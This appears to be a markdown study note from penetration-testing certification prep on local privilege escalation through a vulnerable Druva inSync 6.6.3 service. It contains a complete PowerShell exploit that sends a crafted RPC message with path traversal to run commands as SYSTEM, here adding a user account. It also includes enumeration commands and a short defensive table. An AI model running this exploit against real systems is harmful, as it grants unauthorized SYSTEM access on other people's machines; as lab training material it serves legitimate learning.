```markdown
---
tags:
  - cpts
  - penetration-testing
  - vulnerable-services-privilege-escalation
date: "{{DATE}}"
status: complete
difficulty: intermediate
---

# Vulnerable Services Privilege Escalation

> **🎯 Objective:** Identify and exploit vulnerabilities in third-party services to escalate privileges.

---

## 📋 Overview

Vulnerable third-party services provide privilege escalation opportunities even on well-patched systems. Users installing software or organizations using vulnerable applications create attack vectors. Many third-party services run with SYSTEM privileges, making them high-value targets for local privilege escalation.

**Key Concepts:**
- Vulnerable Third-Party Services
- Local Privilege Escalation (LPE)
- Service Enumeration

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
wmic product get name
```

### Service-Specific Enumeration
```bash
netstat -ano | findstr 6064
get-process -Id 3324
get-service | ? {$_.DisplayName -like 'Druva*'}
```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Druva inSync 6.6.3 running on port 6064 | Remote code execution as SYSTEM | Critical |

### Misconfiguration Checklist
- [ ] Running services with elevated privileges
- [ ] Outdated third-party applications
- [ ] Insecure network configurations

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Druva inSync Command Injection
```powershell
$ErrorActionPreference = "Stop"

$cmd = "net user pwnd /add"    # Modify this command

$s = New-Object System.Net.Sockets.Socket(
    [System.Net.Sockets.AddressFamily]::InterNetwork,
    [System.Net.Sockets.SocketType]::Stream,
    [System.Net.Sockets.ProtocolType]::Tcp
)
$s.Connect("127.0.0.1", 6064)

$header = [System.Text.Encoding]::UTF8.GetBytes("inSync PHC RPCW[v0002]")
$rpcType = [System.Text.Encoding]::UTF8.GetBytes("$([char]0x0005)`0`0`0")
$command = [System.Text.Encoding]::Unicode.GetBytes("C:\ProgramData\Druva\inSync4\..\..\..\Windows\System32\cmd.exe /c $cmd");
$length = [System.BitConverter]::GetBytes($command.Length);

$s.Send($header)
$s.Send($rpcType)
$s.Send($length)
$s.Send($command)
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```powershell
whoami
type C:\Users\Administrator\Desktop\VulServices\flag.txt
```

### Persistence & Lateral Movement
N/A

---

## 🗺️ Exam Mental Model

```text
Vulnerable Services -> Enumeration -> Exploitation -> Post-Exploitation
```

> [!SUCCESS] Vulnerable Services Rule of Thumb
> Always check for outdated third-party services running with elevated privileges.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Command Injection in Druva inSync 6.6.3 | Monitor network connections to localhost high ports | Restrict local administrator rights, implement application whitelisting |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Third-party software introduces significant attack surface.
> 2. Service enumeration is critical for identifying vulnerable applications.
> 3. Command injection is common in backup/management software.
> 4. SYSTEM context services provide immediate privilege escalation.
> 5. PowerShell payloads are effective for fileless exploitation.
> 6. Application whitelisting is an essential defensive measure.

---

## 🔗 Related Topics

- [[Vulnerable Applications]]
- [[Local Privilege Escalation]]
- [[Service Enumeration]]

---

## 🧪 Practice

- [ ] HTB Room: ACADEMY-WINLPE-WS01
- [ ] CTF Challenge: Druva inSync 6.6.3 Exploitation
```